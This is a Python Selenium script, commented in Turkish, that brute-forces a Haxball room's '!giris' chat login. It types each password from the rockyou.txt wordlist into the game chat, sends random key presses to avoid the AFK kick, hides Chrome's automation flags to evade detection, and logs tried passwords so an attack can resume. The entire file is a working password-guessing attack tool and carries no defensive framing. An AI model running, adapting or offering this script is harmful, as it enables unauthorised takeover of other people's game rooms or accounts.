from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from webdriver_manager.chrome import ChromeDriverManager
import time
import sys
import os
import random

# ===================== AYARLAR =====================
ROOM_URL = "https://www.haxball.com/play?c=ORNEK_ODA_KODU"
WORDLIST_FILE = "rockyou.txt"
DELAY_BETWEEN_TRIES = 3.0
LOG_FILE = "denenen_parolalar.log"
# ===================================================


def load_wordlist(filepath):
    if not os.path.exists(filepath):
        print(f"[!] Wordlist dosyasi bulunamadi: {filepath}")
        sys.exit(1)

    passwords = []
    with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            pwd = line.strip()
            if pwd:
                passwords.append(pwd)

    print(f"[+] {len(passwords)} parola yuklendi: {filepath}")
    return passwords


def load_already_tried(log_file):
    if not os.path.exists(log_file):
        return set()
    with open(log_file, "r", encoding="utf-8") as f:
        return {line.strip() for line in f if line.strip()}


def log_tried(log_file, password):
    with open(log_file, "a", encoding="utf-8") as f:
        f.write(password + "\n")


def anti_afk(driver):
    key = random.choice([Keys.ARROW_UP, Keys.ARROW_DOWN, Keys.ARROW_LEFT, Keys.ARROW_RIGHT])
    ActionChains(driver).key_down(key).pause(0.3).key_up(key).perform()


def send_chat_message(driver, actions, message):
    actions.send_keys(Keys.ENTER).perform()
    time.sleep(0.3)

    actions = ActionChains(driver)
    actions.send_keys(message).perform()
    time.sleep(0.2)

    actions = ActionChains(driver)
    actions.send_keys(Keys.ENTER).perform()
    time.sleep(0.3)

    return ActionChains(driver)


def main():
    wordlist = sys.argv[1] if len(sys.argv) > 1 else WORDLIST_FILE
    delay = float(sys.argv[2]) if len(sys.argv) > 2 else DELAY_BETWEEN_TRIES

    passwords = load_wordlist(wordlist)
    already_tried = load_already_tried(LOG_FILE)

    if already_tried:
        before = len(passwords)
        passwords = [p for p in passwords if p not in already_tried]
        print(f"[*] Daha once {before - len(passwords)} parola denenmis, kalan: {len(passwords)}")

    if not passwords:
        print("[!] Denenmemis parola kalmadi.")
        sys.exit(0)

    options = webdriver.ChromeOptions()
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    options.add_experimental_option("useAutomationExtension", False)

    print("[*] Chrome baslatiliyor...")
    driver = webdriver.Chrome(
        service=Service(ChromeDriverManager().install()),
        options=options
    )

    try:
        driver.get(ROOM_URL)
        print(f"[*] Sayfa yukleniyor: {ROOM_URL}")
        time.sleep(5)

        iframe = WebDriverWait(driver, 30).until(
            EC.presence_of_element_located((By.CSS_SELECTOR, "iframe.gameframe"))
        )
        driver.switch_to.frame(iframe)
        print("[+] Oyun iframe'ine gecildi.")

        print()
        print("=" * 55)
        print("  Odaya girin ve oyuna katildiginizdan emin olun.")
        print("  Hazir olunca bu terminalde ENTER'a basin.")
        print("=" * 55)
        input()

        game_canvas = driver.find_element(By.TAG_NAME, "canvas")
        driver.execute_script("arguments[0].click();", game_canvas)
        time.sleep(0.5)

        actions = ActionChains(driver)

        print(f"[*] Denemeler basliyor (bekleme: {delay}s)...\n")

        for i, password in enumerate(passwords, 1):
            command = f"!giris {password}"

            progress = f"[{i}/{len(passwords)}]"
            print(f"{progress} Deneniyor: {password}", end="", flush=True)

            actions = send_chat_message(driver, actions, command)
            log_tried(LOG_FILE, password)

            anti_afk(driver)
            time.sleep(delay)
            print(" -> Gonderildi")

        print("\n" + "=" * 55)
        print("  Tum parolalar denendi.")
        print("  Basarili girisi ekranda kontrol edin.")
        print("=" * 55)

    except KeyboardInterrupt:
        print("\n\n[!] Kullanici tarafindan durduruldu.")
    except Exception as e:
        print(f"\n[!] Hata: {e}")
    finally:
        input("\n[*] Tarayiciyi kapatmak icin ENTER'a basin...")
        driver.quit()


if __name__ == "__main__":
    main()
